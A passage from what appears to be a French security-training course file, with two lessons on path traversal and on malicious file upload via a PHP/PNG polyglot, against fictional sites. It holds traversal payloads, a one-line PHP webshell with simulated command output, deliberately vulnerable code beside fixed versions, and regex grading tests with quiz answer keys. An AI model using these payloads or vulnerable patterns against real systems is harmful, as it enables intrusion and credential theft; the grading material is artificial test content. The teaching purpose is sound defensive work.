          "Au-delà du .env, la lecture arbitraire ouvre : /etc/passwd et les clés SSH privées du serveur, les journaux applicatifs (avec des jetons de session), le code source et les fichiers de configuration, voire les documents d'autres clients sur un stockage mutualisé. Sur des applications PHP anciennes, une inclusion de fichier local (LFI) peut même devenir une exécution de code par empoisonnement de journaux.",
          "La défense canonique est la normalisation puis le contrôle de racine : résoudre le chemin (path.resolve, realpath) puis vérifier qu'il commence par la racine autorisée — après normalisation, jamais avant. À cela s'ajoutent une allowlist d'extensions et, mieux, la suppression totale du contrôle de chemin côté client : les fichiers sont servis via un identifiant opaque (UUID) résolu en base de données.",
          "Dernier filet : le principe du moindre privilège sur le système de fichiers. Le processus applicatif ne doit pouvoir lire que le volume de documents, avec un utilisateur dédié sans accès aux clés, au code source ni aux données des autres services.",
        ],
        impact: [
          "Lecture du .env : chaîne de connexion complète à la base (1,2 million de documents clients chez DocuVault) — amende RGPD potentielle jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Vol du JWT_SECRET : l'attaquant signe des jetons valides et usurpe n'importe quel utilisateur, administrateur compris.",
          "Lecture de /etc/passwd, des clés SSH privées et du code source : préparation d'un pivot complet vers l'infrastructure interne.",
          "Rupture de confidentialité inter-clients : sur un stockage mutualisé mal isolé, 100 % des fichiers du volume sont lisibles en bouclant sur les identifiants.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — concaténation du paramètre file (Express)",
            codeVulnere:
              "app.get('/download', async (req, res) => {\n  const fichier = req.query.file;              // ex. reports/q3-2025.pdf\n  const chemin = 'storage/' + fichier;         // concaténation non contrôlée\n  try {\n    const contenu = await fs.promises.readFile(chemin);\n    res.type('application/octet-stream').send(contenu);\n  } catch {\n    res.status(404).json({ erreur: 'Fichier introuvable.' });\n  }\n});",
            titreSecurise: "Sécurisé — path.resolve + contrôle de racine + allowlist d'extensions",
            codeSecurise:
              "const RACINE = path.resolve(__dirname, 'storage');\nconst EXTENSIONS_AUTORISEES = ['.pdf', '.png', '.jpg', '.docx'];\n\napp.get('/download', async (req, res) => {\n  // Normaliser d'abord : le chemin résolu doit rester DANS la racine\n  const chemin = path.resolve(RACINE, req.query.file);\n  if (!chemin.startsWith(RACINE + path.sep)) {\n    return res.status(400).json({ erreur: 'Chemin invalide.' });\n  }\n  if (!EXTENSIONS_AUTORISEES.includes(path.extname(chemin).toLowerCase())) {\n    return res.status(400).json({ erreur: 'Type de fichier non autorisé.' });\n  }\n  res.sendFile(chemin); // Encore mieux : un identifiant opaque (UUID) résolu en base\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — readfile sur un chemin concaténé",
            codeVulnere:
              "// endpoint : /download.php?file=reports/q3-2025.pdf\n$fichier = $_GET['file'];\n$chemin = 'storage/' . $fichier;               // concaténation non contrôlée\nif (file_exists($chemin)) {\n    header('Content-Type: application/octet-stream');\n    readfile($chemin);\n} else {\n    http_response_code(404);\n}",
            titreSecurise: "Sécurisé — realpath + str_starts_with + allowlist d'extensions",
            codeSecurise:
              "define('RACINE', __DIR__ . '/storage');\n$EXTENSIONS_AUTORISEES = ['pdf', 'png', 'jpg', 'docx'];\n\n$fichier = $_GET['file'] ?? '';\n// realpath() résout les ../ : le résultat doit rester DANS la racine\n$chemin = realpath(RACINE . '/' . $fichier);\nif ($chemin === false || !str_starts_with($chemin, RACINE . DIRECTORY_SEPARATOR)) {\n    http_response_code(400);\n    exit;\n}\n$extension = strtolower(pathinfo($chemin, PATHINFO_EXTENSION));\nif (!in_array($extension, $EXTENSIONS_AUTORISEES, true)) {\n    http_response_code(400);\n    exit;\n}\nheader('Content-Type: application/octet-stream');\nreadfile($chemin);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — send_file sur un chemin concaténé (Flask)",
            codeVulnere:
              "@app.get('/download')\ndef telecharger():\n    fichier = request.args.get('file', '')\n    chemin = 'storage/' + fichier             # concaténation non contrôlée\n    try:\n        return send_file(chemin)\n    except FileNotFoundError:\n        return {'erreur': 'Fichier introuvable.'}, 404",
            titreSecurise: "Sécurisé — os.path.realpath + contrôle de racine + allowlist",
            codeSecurise:
              "RACINE = os.path.abspath('storage')\nEXTENSIONS_AUTORISEES = {'.pdf', '.png', '.jpg', '.docx'}\n\n@app.get('/download')\ndef telecharger():\n    # realpath() résout les ../ : le résultat doit rester DANS la racine\n    chemin = os.path.realpath(os.path.join(RACINE, request.args.get('file', '')))\n    if not chemin.startswith(RACINE + os.sep):\n        return {'erreur': 'Chemin invalide.'}, 400\n    if os.path.splitext(chemin)[1].lower() not in EXTENSIONS_AUTORISEES:\n        return {'erreur': 'Type de fichier non autorisé.'}, 400\n    return send_file(chemin)",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — Paths.get sur une chaîne concaténée",
            codeVulnere:
              "@GetMapping(\"/download\")\npublic void telecharger(@RequestParam String file, HttpServletResponse response)\n        throws Exception {\n    Path chemin = Paths.get(\"storage/\" + file);   // concaténation non contrôlée\n    byte[] contenu = Files.readAllBytes(chemin);\n    response.setContentType(\"application/octet-stream\");\n    response.getOutputStream().write(contenu);\n}",
            titreSecurise: "Sécurisé — Path.normalize + startsWith(RACINE) + allowlist",
            codeSecurise:
              "private static final Path RACINE = Paths.get(\"storage\").toAbsolutePath().normalize();\nprivate static final Set<String> EXTENSIONS_AUTORISEES = Set.of(\"pdf\", \"png\", \"jpg\", \"docx\");\n\n@GetMapping(\"/download\")\npublic void telecharger(@RequestParam String file, HttpServletResponse response)\n        throws Exception {\n    // normalize() résout les ../ : le chemin final doit rester DANS la racine\n    Path chemin = RACINE.resolve(file).normalize();\n    if (!chemin.startsWith(RACINE)) {\n        response.sendError(HttpServletResponse.SC_BAD_REQUEST, \"Chemin invalide.\");\n        return;\n    }\n    String extension = FilenameUtils.getExtension(chemin.toString()).toLowerCase();\n    if (!EXTENSIONS_AUTORISEES.contains(extension)) {\n        response.sendError(HttpServletResponse.SC_BAD_REQUEST, \"Type non autorisé.\");\n        return;\n    }\n    response.setContentType(\"application/octet-stream\");\n    Files.copy(chemin, response.getOutputStream());\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez l'endpoint de téléchargement dans l'éditeur. Le correctif attendu normalise le chemin (resolve/realpath/normalize), vérifie qu'il reste dans la racine de stockage et applique une allowlist d'extensions. Cliquez ensuite sur « Tester mon correctif » : la lecture du .env doit échouer et le rapport Q3 doit toujours se télécharger.",
        codeVulnere: {
          nodejs:
            "app.get('/download', async (req, res) => {\n  // TODO CORRIGE : concaténation du paramètre file sans normalisation (path traversal)\n  const fichier = req.query.file;\n  const chemin = 'storage/' + fichier;\n  const contenu = await fs.promises.readFile(chemin);\n  res.type('application/octet-stream').send(contenu);\n});",
          php:
            "// TODO CORRIGE : concaténation du paramètre file sans normalisation (path traversal)\n$fichier = $_GET['file'];\n$chemin = 'storage/' . $fichier;\nif (file_exists($chemin)) {\n    header('Content-Type: application/octet-stream');\n    readfile($chemin);\n} else {\n    http_response_code(404);\n}",
          python:
            "@app.get('/download')\ndef telecharger():\n    # TODO CORRIGE : concaténation du paramètre file sans normalisation (path traversal)\n    fichier = request.args.get('file', '')\n    chemin = 'storage/' + fichier\n    return send_file(chemin)",
          java:
            '// TODO CORRIGE : concaténation du paramètre file sans normalisation (path traversal)\n@GetMapping("/download")\npublic void telecharger(@RequestParam String file, HttpServletResponse response) throws Exception {\n    Path chemin = Paths.get("storage/" + file);\n    byte[] contenu = Files.readAllBytes(chemin);\n    response.setContentType("application/octet-stream");\n    response.getOutputStream().write(contenu);\n}',
        },
        codeSolution: {
          nodejs:
            "const RACINE = path.resolve(__dirname, 'storage');\nconst EXTENSIONS_AUTORISEES = ['.pdf', '.png', '.jpg', '.docx'];\n\napp.get('/download', async (req, res) => {\n  // Normaliser d'abord : le chemin résolu doit rester DANS la racine\n  const chemin = path.resolve(RACINE, req.query.file);\n  if (!chemin.startsWith(RACINE + path.sep)) {\n    return res.status(400).json({ erreur: 'Chemin invalide.' });\n  }\n  if (!EXTENSIONS_AUTORISEES.includes(path.extname(chemin).toLowerCase())) {\n    return res.status(400).json({ erreur: 'Type de fichier non autorisé.' });\n  }\n  res.sendFile(chemin);\n});",
          php:
            "define('RACINE', __DIR__ . '/storage');\n$EXTENSIONS_AUTORISEES = ['pdf', 'png', 'jpg', 'docx'];\n\n$fichier = $_GET['file'] ?? '';\n// realpath() résout les ../ : le résultat doit rester DANS la racine\n$chemin = realpath(RACINE . '/' . $fichier);\nif ($chemin === false || !str_starts_with($chemin, RACINE . DIRECTORY_SEPARATOR)) {\n    http_response_code(400);\n    exit(json_encode(['erreur' => 'Chemin invalide.']));\n}\n$extension = strtolower(pathinfo($chemin, PATHINFO_EXTENSION));\nif (!in_array($extension, $EXTENSIONS_AUTORISEES, true)) {\n    http_response_code(400);\n    exit(json_encode(['erreur' => 'Type de fichier non autorisé.']));\n}\nheader('Content-Type: application/octet-stream');\nreadfile($chemin);",
          python:
            "RACINE = os.path.abspath('storage')\nEXTENSIONS_AUTORISEES = {'.pdf', '.png', '.jpg', '.docx'}\n\n@app.get('/download')\ndef telecharger():\n    # realpath() résout les ../ : le résultat doit rester DANS la racine\n    chemin = os.path.realpath(os.path.join(RACINE, request.args.get('file', '')))\n    if not chemin.startswith(RACINE + os.sep):\n        return {'erreur': 'Chemin invalide.'}, 400\n    if os.path.splitext(chemin)[1].lower() not in EXTENSIONS_AUTORISEES:\n        return {'erreur': 'Type de fichier non autorisé.'}, 400\n    return send_file(chemin)",
          java:
            'private static final Path RACINE = Paths.get("storage").toAbsolutePath().normalize();\nprivate static final Set<String> EXTENSIONS_AUTORISEES = Set.of("pdf", "png", "jpg", "docx");\n\n@GetMapping("/download")\npublic void telecharger(@RequestParam String file, HttpServletResponse response) throws Exception {\n    // normalize() résout les ../ : le chemin final doit rester DANS la racine\n    Path chemin = RACINE.resolve(file).normalize();\n    if (!chemin.startsWith(RACINE)) {\n        response.sendError(HttpServletResponse.SC_BAD_REQUEST, "Chemin invalide.");\n        return;\n    }\n    String extension = FilenameUtils.getExtension(chemin.toString()).toLowerCase();\n    if (!EXTENSIONS_AUTORISEES.contains(extension)) {\n        response.sendError(HttpServletResponse.SC_BAD_REQUEST, "Type non autorisé.");\n        return;\n    }\n    response.setContentType("application/octet-stream");\n    Files.copy(chemin, response.getOutputStream());\n}',
        },
        tests: {
          nodejs: [
            { description: "Aucune concaténation brute du paramètre file sans normalisation", type: "interdit", pattern: "\\+\\s*(fichier|file)\\b" },
            { description: "Normalisation du chemin (path.resolve/normalize ou realpath)", type: "requis", pattern: "path\\.(resolve|normalize|join)|realpath" },
            { description: "Contrôle que le chemin normalisé reste dans la racine (startsWith)", type: "requis", pattern: "startsWith\\s*\\(\\s*RACINE" },
            { description: "Allowlist d'extensions", type: "requis", pattern: "EXTENSIONS|extname|endsWith" },
          ],
          php: [
            { description: "Aucune concaténation directe de la valeur utilisateur au dossier storage/", type: "interdit", pattern: "'storage/'\\s*\\.\\s*\\$fichier" },
            { description: "realpath et contrôle de racine appliqués", type: "requis", pattern: "realpath|str_starts_with|RACINE" },
            { description: "Allowlist d'extensions (in_array)", type: "requis", pattern: "in_array|EXTENSIONS|pathinfo" },
          ],
          python: [
            { description: "Aucune concaténation directe de la valeur utilisateur au dossier storage/", type: "interdit", pattern: "'storage/'\\s*\\+\\s*fichier" },
            { description: "Normalisation du chemin (os.path.realpath/abspath/join)", type: "requis", pattern: "os\\.path\\.(realpath|abspath|join)" },
            { description: "Contrôle que le chemin normalisé reste dans la racine", type: "requis", pattern: "startswith\\s*\\(\\s*RACINE|RACINE" },
            { description: "Allowlist d'extensions", type: "requis", pattern: "EXTENSIONS|splitext" },
          ],
          java: [
            { description: "Aucune concaténation directe du paramètre file au chemin de stockage", type: "interdit", pattern: "\"storage/\"\\s*\\+\\s*file" },
            { description: "Paths.get().resolve().normalize() appliqué", type: "requis", pattern: "Paths\\.get|\\.resolve\\(|\\.normalize\\(\\)" },
            { description: "Contrôle que le chemin normalisé reste dans la racine (startsWith)", type: "requis", pattern: "startsWith\\s*\\(\\s*RACINE\\s*\\)" },
            { description: "Allowlist d'extensions", type: "requis", pattern: "EXTENSIONS|getExtension" },
          ],
        },
      },
      indices: [
        "Le paramètre file est collé directement au dossier storage/. Que fait chaque séquence ../ dans un chemin de système de fichiers ?",
        "Deux remontées ../ depuis storage/ vous amènent à la racine du projet, où se trouve le fichier .env. Si le serveur filtre les ../, essayez l'encodage URL (%2e%2e%2f) ou la double écriture ....//",
        "URL à saisir : https://docuvault.local/download?file=../../.env — puis essayez file=../../etc/passwd pour confirmer la lecture arbitraire.",
      ],
      memo:
        "# Mémo — Path Traversal\n\n## Reconnaissance\n- Paramètres qui désignent un fichier : ?file=, ?path=, ?doc=, ?tpl=, ?lang=\n- Payloads : ../../.env, ../../etc/passwd, ....//....//.env, %2e%2e%2f, ..\\ (Windows)\n- Chercher aussi les chemins absolus acceptés (?file=/etc/passwd)\n\n## Impact\n- Lecture du .env (DATABASE_URL, JWT_SECRET), des clés SSH, du code source ; pivot vers RCE (LFI + logs).\n\n## Défense (par ordre de robustesse)\n1. **Identifiants opaques** : UUID en base de données — l'utilisateur ne voit aucun chemin.\n2. **Normaliser puis contrôler** : path.resolve/realpath puis startsWith(RACINE) — après normalisation, jamais avant.\n3. **Allowlist d'extensions** et de répertoires (jamais de liste noire de chaînes).\n4. **Moindre privilège** : l'utilisateur du service ne lit que le volume de documents.\n\n## Réflexe Blue Team\n> Toute valeur de chemin qui traverse le code sans être normalisée puis bornée est une faille CWE-22.",
    },
    quiz: [
      {
        question: "Que se passe-t-il exactement quand le serveur traite ?file=../../.env avec le code fs.readFile('storage/' + file) ?",
        options: [
          "Le serveur refuse le chemin car il contient des points",
          "Le système de fichiers normalise le chemin : storage/../../.env désigne le .env à la racine du projet, lu et servi au client",
          "Node.js bloque automatiquement tout chemin hors du répertoire courant",
          "Le serveur crée automatiquement un dossier de confinement",
        ],
        correctIndex: 1,
        explanation:
          "La concaténation produit storage/../../.env, que le système de fichiers résout en remontant deux niveaux depuis storage/. Aucune couche du runtime n'empêche cette lecture : seul le code applicatif peut la borner.",
      },
      {
        question: "Pourquoi remplacer « ../ » par une chaîne vide dans le paramètre ne suffit-il pas ?",
        options: [
          "Parce que le remplacement doit se faire côté serveur uniquement",
          "Parce que les navigateurs réencodent automatiquement le payload après filtrage",
          "Parce que ....// redevient ../ après un seul passage de nettoyage (double écriture)",
          "Parce que ../ n'est pas le seul séparateur de répertoires valide",
        ],
        correctIndex: 2,
        explanation:
          "Le nettoyage destructif s'applique une seule fois : ....// devient ../ après suppression du premier ../. Un nettoyeur itératif, ou mieux une normalisation bornée, est indispensable.",
      },
      {
        question: "Quelle combinaison constitue la défense robuste contre le path traversal ?",
        options: [
          "Normaliser le chemin (resolve/realpath) puis vérifier qu'il reste dans la racine, avec des identifiants de fichiers opaques (UUID)",
          "Bloquer les chaînes ../ et ..\\ dans une liste noire",
          "Limiter la longueur du paramètre file à 50 caractères",
          "Chiffrer le paramètre file dans l'URL",
        ],
        correctIndex: 0,
        explanation:
          "La normalisation bornée traite toutes les variantes d'écriture d'un coup, car elle compare des chemins résolus. L'identifiant opaque supprime même le problème : l'utilisateur ne contrôle plus aucun fragment de chemin.",
      },
      {
        question: "Quel est l'avantage principal de servir les fichiers par un UUID généré côté serveur ?",
        options: [
          "Les URLs sont plus courtes et plus jolies",
          "L'utilisateur ne contrôle plus aucun fragment du chemin : la traversée devient structurellement impossible",
          "Cela accélère la lecture disque",
          "Cela évite de gérer les extensions de fichiers",
        ],
        correctIndex: 1,
        explanation:
          "Le chemin réel est résolu en base de données à partir de l'identifiant : aucun caractère fourni par l'utilisateur n'atteint le système de fichiers. C'est la seule défense qui élimine la faille plutôt que de la filtrer.",
      },
    ],
  },
  {
    slug: "unrestricted-file-upload",
    title: "Upload de fichiers malveillants & Polyglottes",
    category: "API, Fichiers & Cloud",
    difficulty: "INTERMEDIAIRE",
    xpReward: 250,
    estimatedMinutes: 25,
    order: 22,
    summary:
      "Passez outre la vérification d'extension de la galerie ArtFrame en forgeant un polyglotte PHP/PNG, obtenez l'exécution d'un webshell dans /uploads, puis sécurisez : octets magiques réels, renommage UUID et stockage hors du répertoire exécutable.",
    content: {
      contexte:
        "ArtFrame est une galerie d'art en ligne où chaque artiste dispose d'un profil avec avatar. L'upload est traité par un module hérité d'un ancien site PHP : le nouveau frontend vérifie l'extension côté navigateur, et le serveur se contente de rejouer ce contrôle sur le nom du fichier avant de déposer l'original dans /var/www/artframe/public/uploads. Ce répertoire est servi par Apache avec mod_php actif pour tout le site — un héritage de la migration. L'équipe pense être protégée « car le contrôle d'image est en place ».",
      mission:
        "Envoyez un fichier qui franchit le contrôle d'extension mais qui s'exécute comme du PHP sur le serveur : démontrez un webshell en obtenant le résultat de la commande id, puis corrigez avec la validation du type réel, le renommage opaque et un stockage sans exécution.",
      simulation: {
        siteUrl: "https://artframe.local/profil/avatar",
        siteTitre: "ArtFrame — Mon profil d'artiste",
        siteDescription:
          "Personnalisez votre galerie : envoyez votre avatar (PNG ou JPG, 5 Mo maximum). Le fichier est publié dans votre espace public.",
        type: "editeur",
        bouton: "Envoyer le fichier",
        editeur: {
          label: "Décrivez le fichier envoyé (nom + en-tête binaire)",
          placeholder: "nom.ext + octets magiques",
          valeurDepart: "avatar.png\nPNG\r\n\u001a\n…",
        },
        champValidation: "editeur",
        patternsReussite: ["\\.php|\\.phtml|\\.jsp|\\.asp", "<\\?php|<%|<%@"],
        messageSucces:
          "Upload malveillant accepté — /uploads/avatar.php s'exécute côté serveur : uid=33(www-data).",
        donneesExtraites: [
          "GET /uploads/avatar.php?cmd=id → uid=33(www-data) gid=33(www-data) groupes=33(www-data)",
          "GET /uploads/avatar.php?cmd=cat+/var/www/artframe/.env → DB_HOST et DB_PASSWORD exposés",
          "Signature PNG forgée (\u0089PNG\r\n\u001a\n) en tête : le contrôle « est-ce une image ? » est franchi",
          "mod_php actif sur /uploads : tout fichier .php y est exécuté, pas seulement servi",
        ],
        devtools: {
          methode: "POST",
          url: "https://artframe.local/upload",
          statutSucces: 200,
          corpsSucces:
            '{ "statut": "ok", "fichier": "avatar.php", "url": "/uploads/avatar.php" }\n\nGET /uploads/avatar.php?cmd=id\nuid=33(www-data) gid=33(www-data) groupes=33(www-data)',
          statutEchec: 403,
          corpsEchec: '{ "erreur": "Extension non autorisée — seuls .png et .jpg sont acceptés." }',
        },
      },
      sousLeCapot: {
        titreMono: "Chaîne de traitement de l'upload (Apache + mod_php, héritage PHP)",
        explication:
          "La seule vérification serveur porte sur le nom du fichier : l'extension décide de tout. Le contenu n'est jamais inspecté — aucune lecture des octets magiques — et le fichier est déposé tel quel dans un répertoire où PHP s'exécute. Le serveur reçoit donc un fichier .php dont l'en-tête imite un PNG, et Apache l'exécute au premier appel.",
        lignes: [
          { texte: "// src/upload/avatar.php (héritage) — contrôle côté serveur", type: "commentaire" },
          { texte: "$nom = $_FILES['avatar']['name'];", type: "normal" },
          { texte: "$extension = strtolower(pathinfo($nom, PATHINFO_EXTENSION));", type: "normal" },
          { texte: "if (!in_array($extension, ['png', 'jpg'])) die('Extension non autorisée');", type: "normal" },
          { texte: "move_uploaded_file($_FILES['avatar']['tmp_name'], '/var/www/artframe/public/uploads/' . $nom);", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "// Fichier envoyé par l'attaquant :", type: "commentaire" },
          { texte: "avatar.php + \u0089PNG\r\n\u001a\n + <?php system($_GET['cmd']); ?>", type: "injecte" },
          { texte: "// aucun contrôle des octets magiques : le contenu n'est jamais lu (finfo absent)", type: "commentaire" },
          { texte: "", type: "normal" },
          { texte: "Contrôle « image » franchi : la signature PNG forgée satisfait le filtre d'extension", type: "resultat" },
          { texte: "GET /uploads/avatar.php?cmd=id → uid=33(www-data) — mod_php exécute le fichier", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Upload : le nom du fichier n'est pas son contenu",
        paragraphs: [
          "Une faille d'upload non restreint (CWE-434 : Unrestricted Upload of File with Dangerous Type) apparaît dès que le serveur décide en fonction du nom, de la taille ou d'un en-tête déclaré par le client. L'extension, le MIME déclaré et le nom du fichier sont des données contrôlées par l'attaquant : la seule preuve du type réel réside dans les octets magiques du contenu — 89 50 4E 47 0D 0A 1A 0A pour un PNG, FF D8 FF pour un JPEG. OWASP classe cette famille dans A04:2021 – Insecure Design : le circuit de validation est mal conçu de bout en bout.",
          "Un polyglotte est un fichier valide pour plusieurs interpréteurs simultanément : la signature PNG en tête satisfait le contrôle d'image, et le code PHP derrière est exécuté par le serveur. Cette technique franchit les protections naïves sans jamais violer la syntaxe de l'un des formats. Elle illustre une règle générale : un fichier n'est pas « sûr » parce qu'il ressemble à une image — il est sûr parce que son contenu a été vérifié et parce qu'il ne peut plus être interprété.",
          "L'exécution dépend enfin de la configuration de service : un répertoire où l'interpréteur est actif (mod_php, servlet JSP, application ASP.NET) transforme tout fichier malveillant déposé en code exécuté. Historiquement, des serveurs entiers ont été compromis par un simple .htaccess uploadable qui ajoutait des handlers PHP sur des extensions arbitraires.",
          "La défense est un empilement de verrous : valider le type réel via les octets magiques (finfo en PHP, python-magic, Apache Tika, file-type en Node), renommer le fichier avec un identifiant opaque généré côté serveur, stocker hors du webroot (bucket S3 privé, répertoire sans exécution), servir via un endpoint qui impose Content-Type et Content-Disposition, limiter la taille, passer l'antivirus, et désactiver toute interprétation dans le répertoire de stockage.",
          "Le ré-encodage est un verrou supplémentaire élégant : régénérer l'image avec sharp ou Pillow détruit métadonnées et payloads embarqués, puisque seuls les pixels sont conservés. Un fichier qui refuse de se ré-encoder n'est pas une image valide et doit être rejeté.",
        ],
        impact: [
          "Webshell = exécution de code à distance sous www-data : botnets et cryptominage — factures cloud multipliées par 3 à 10 en quelques jours.",
          "Pivot immédiat : lecture des variables d'environnement du serveur → credentials de base de données, buckets S3, clés d'API.",
          "Défiguration du site et hébergement de phishing sur votre domaine : inscription sur les listes noires (Safe Browsing), perte de confiance des artistes.",
          "Exfiltration de la base clients via le webshell — RGPD : jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — nom conservé et contrôle d'extension postérieur au stockage",
            codeVulnere:
              "const stockage = multer.diskStorage({\n  destination: 'public/uploads/',\n  filename: (req, file, cb) => cb(null, file.originalname), // nom client conservé tel quel\n});\nconst upload = multer({ storage: stockage });\n\napp.post('/upload', upload.single('avatar'), (req, res) => {\n  if (!/\\.(png|jpg)$/i.test(req.file.originalname)) {\n    return res.status(403).json({ erreur: 'Extension non autorisée.' });\n  }\n  res.json({ url: '/uploads/' + req.file.filename }); // fichier déjà écrit sur le disque\n});",
            titreSecurise: "Sécurisé — octets magiques réels, renommage UUID, stockage S3 sans exécution",
            codeSecurise:
              "const TYPE_IMAGE = require('file-type'); // lecture des octets magiques\nconst stockage = multer.memoryStorage(); // rien n'est écrit avant validation\n\napp.post('/upload', upload.single('avatar'), async (req, res) => {\n  const type = await TYPE_IMAGE.fromBuffer(req.file.buffer);\n  if (!type || !['image/png', 'image/jpeg'].includes(type.mime)) {\n    return res.status(400).json({ erreur: 'Le contenu n'est pas une image valide.' });\n  }\n  if (req.file.size > 5 * 1024 * 1024) {\n    return res.status(400).json({ erreur: 'Fichier trop volumineux.' });\n  }\n  // Renommage opaque + stockage hors webroot (bucket sans exécution)\n  const cle = `avatars/${randomUUID()}${type.ext}`;\n  await s3.putObject({ Bucket: 'artframe-medias', Key: cle, Body: req.file.buffer });\n  res.json({ url: `https://medias.artframe.local/${cle}` });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — décision sur l'extension du nom, dépôt dans le webroot",
            codeVulnere:
              "$nom = $_FILES['avatar']['name'];\n$extension = strtolower(pathinfo($nom, PATHINFO_EXTENSION));\nif (!in_array($extension, ['png', 'jpg'])) {\n    http_response_code(403);\n    die('Extension non autorisée');\n}\nmove_uploaded_file($_FILES['avatar']['tmp_name'], '/var/www/artframe/public/uploads/' . $nom);\necho json_encode(['url' => '/uploads/' . $nom]);",
            titreSecurise: "Sécurisé — finfo sur le contenu, renommage opaque, stockage hors webroot",
            codeSecurise:
              "$fichier = $_FILES['avatar'];\n// Validation du VRAI type via les octets magiques (finfo)\n$finfo = new finfo(FILEINFO_MIME_TYPE);\n$mime = $finfo->file($fichier['tmp_name']);\nif (!in_array($mime, ['image/png', 'image/jpeg'], true)) {\n    http_response_code(400);\n    die(json_encode(['erreur' => 'Le contenu n'est pas une image valide.']));\n}\nif ($fichier['size'] > 5 * 1024 * 1024) {\n    http_response_code(400);\n    die(json_encode(['erreur' => 'Fichier trop volumineux.']));\n}\n// Renommage opaque + stockage hors webroot\n$cle = 'avatars/' . bin2hex(random_bytes(16)) . '.img';\n$destination = '/var/artframe-stockage/' . $cle; // jamais sous public/\nmove_uploaded_file($fichier['tmp_name'], $destination);\necho json_encode(['url' => '/medias/' . $cle]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — endswith sur le nom, fichier sauvegardé tel quel",
            codeVulnere:
              "@app.post('/upload')\ndef upload():\n    fichier = request.files['avatar']\n    nom = fichier.filename\n    if not nom.lower().endswith(('.png', '.jpg')):\n        return {'erreur': 'Extension non autorisée.'}, 403\n    fichier.save(f'public/uploads/{nom}')  # nom client conservé tel quel\n    return {'url': f'/uploads/{nom}'}",
            titreSecurise: "Sécurisé — python-magic, renommage UUID, upload vers S3",
            codeSecurise:
              "import magic, uuid\n\n@app.post('/upload')\ndef upload():\n    fichier = request.files['avatar']\n    if len(fichier.read()) > 5 * 1024 * 1024:\n        return {'erreur': 'Fichier trop volumineux.'}, 400\n    fichier.seek(0)\n    # Validation du VRAI type via les octets magiques\n    mime = magic.from_buffer(fichier.read(2048), mime=True)\n    if mime not in ('image/png', 'image/jpeg'):\n        return {'erreur': 'Le contenu n'est pas une image valide.'}, 400\n    # Renommage opaque + stockage hors webroot (bucket sans exécution)\n    cle = f'avatars/{uuid.uuid4()}.img'\n    s3.upload_fileobj(fichier, 'artframe-medias', cle)\n    return {'url': f'https://medias.artframe.local/{cle}'}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — endsWith sur le nom d'origine, dépôt dans public/uploads",
            codeVulnere:
              "@PostMapping(\"/upload\")\npublic Map<String, String> upload(@RequestParam MultipartFile avatar) throws Exception {\n    String nom = avatar.getOriginalFilename();\n    if (nom == null || !(nom.endsWith(\".png\") || nom.endsWith(\".jpg\"))) {\n        throw new ResponseStatusException(HttpStatus.FORBIDDEN, \"Extension non autorisée.\");\n    }\n    Path destination = Paths.get(\"public/uploads/\" + nom); // nom client conservé\n    avatar.transferTo(destination);\n    return Map.of(\"url\", \"/uploads/\" + nom);\n}",
            titreSecurise: "Sécurisé — Apache Tika sur le contenu, renommage UUID, stockage S3",
            codeSecurise:
              "private static final Set<String> MIMES_AUTORISES = Set.of(\"image/png\", \"image/jpeg\");\n\n@PostMapping(\"/upload\")\npublic Map<String, String> upload(@RequestParam MultipartFile avatar) throws Exception {\n    if (avatar.getSize() > 5 * 1024 * 1024) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Fichier trop volumineux.\");\n    }\n    // Validation du VRAI type via les octets magiques (Apache Tika)\n    try (InputStream flux = avatar.getInputStream()) {\n        String mime = new Tika().detect(flux);\n        if (!MIMES_AUTORISES.contains(mime)) {\n            throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Contenu non image.\");\n        }\n    }\n    // Renommage opaque + stockage hors webroot (bucket sans exécution)\n    String cle = \"avatars/\" + UUID.randomUUID() + \".img\";\n    s3.putObject(\"artframe-medias\", cle, avatar.getInputStream(), null);\n    return Map.of(\"url\", \"https://medias.artframe.local/\" + cle);\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le module d'upload dans l'éditeur. Le correctif attendu remplace le contrôle de nom par la validation du type réel (octets magiques), renomme le fichier de façon opaque et le stocke hors du répertoire exécutable. Cliquez ensuite sur « Tester mon correctif » : l'avatar.php polyglotte doit être rejeté et l'avatar.png légitime doit toujours être accepté.",
        codeVulnere: {
          nodejs:
            "const stockage = multer.diskStorage({\n  destination: 'public/uploads/',\n  filename: (req, file, cb) => cb(null, file.originalname),\n});\nconst upload = multer({ storage: stockage });\n\napp.post('/upload', upload.single('avatar'), (req, res) => {\n  // TODO CORRIGE : contrôle fondé sur le nom, fichier déjà stocké dans le webroot\n  if (!/\\.(png|jpg)$/i.test(req.file.originalname)) {\n    return res.status(403).json({ erreur: 'Extension non autorisée.' });\n  }\n  res.json({ url: '/uploads/' + req.file.filename });\n});",
          php:
            "// TODO CORRIGE : contrôle fondé sur l'extension du nom, dépôt dans le webroot\n$nom = $_FILES['avatar']['name'];\n$extension = strtolower(pathinfo($nom, PATHINFO_EXTENSION));\nif (!in_array($extension, ['png', 'jpg'])) {\n    http_response_code(403);\n    die('Extension non autorisée');\n}\nmove_uploaded_file($_FILES['avatar']['tmp_name'], '/var/www/artframe/public/uploads/' . $nom);\necho json_encode(['url' => '/uploads/' . $nom]);",
          python:
            "@app.post('/upload')\ndef upload():\n    # TODO CORRIGE : contrôle fondé sur le nom, fichier stocké tel quel\n    fichier = request.files['avatar']\n    nom = fichier.filename\n    if not nom.lower().endswith(('.png', '.jpg')):\n        return {'erreur': 'Extension non autorisée.'}, 403\n    fichier.save(f'public/uploads/{nom}')\n    return {'url': f'/uploads/{nom}'}",
          java:
